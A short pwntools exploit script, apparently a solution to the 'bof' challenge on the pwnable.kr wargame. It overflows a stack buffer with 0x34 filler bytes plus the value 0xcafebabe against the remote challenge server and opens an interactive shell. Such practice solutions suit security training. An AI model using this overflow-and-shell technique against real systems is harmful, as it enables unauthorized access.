from pwn import *

PROG = './bof'
exe = ELF(PROG)

### ------------------ EXPLOIT ------------------ ###

#r = process(PROG)
r = remote('pwnable.kr', 9000)

pay = b'A' * 0x34
pay += p32(0xcafebabe)

r.sendline(pay)

r.interactive()
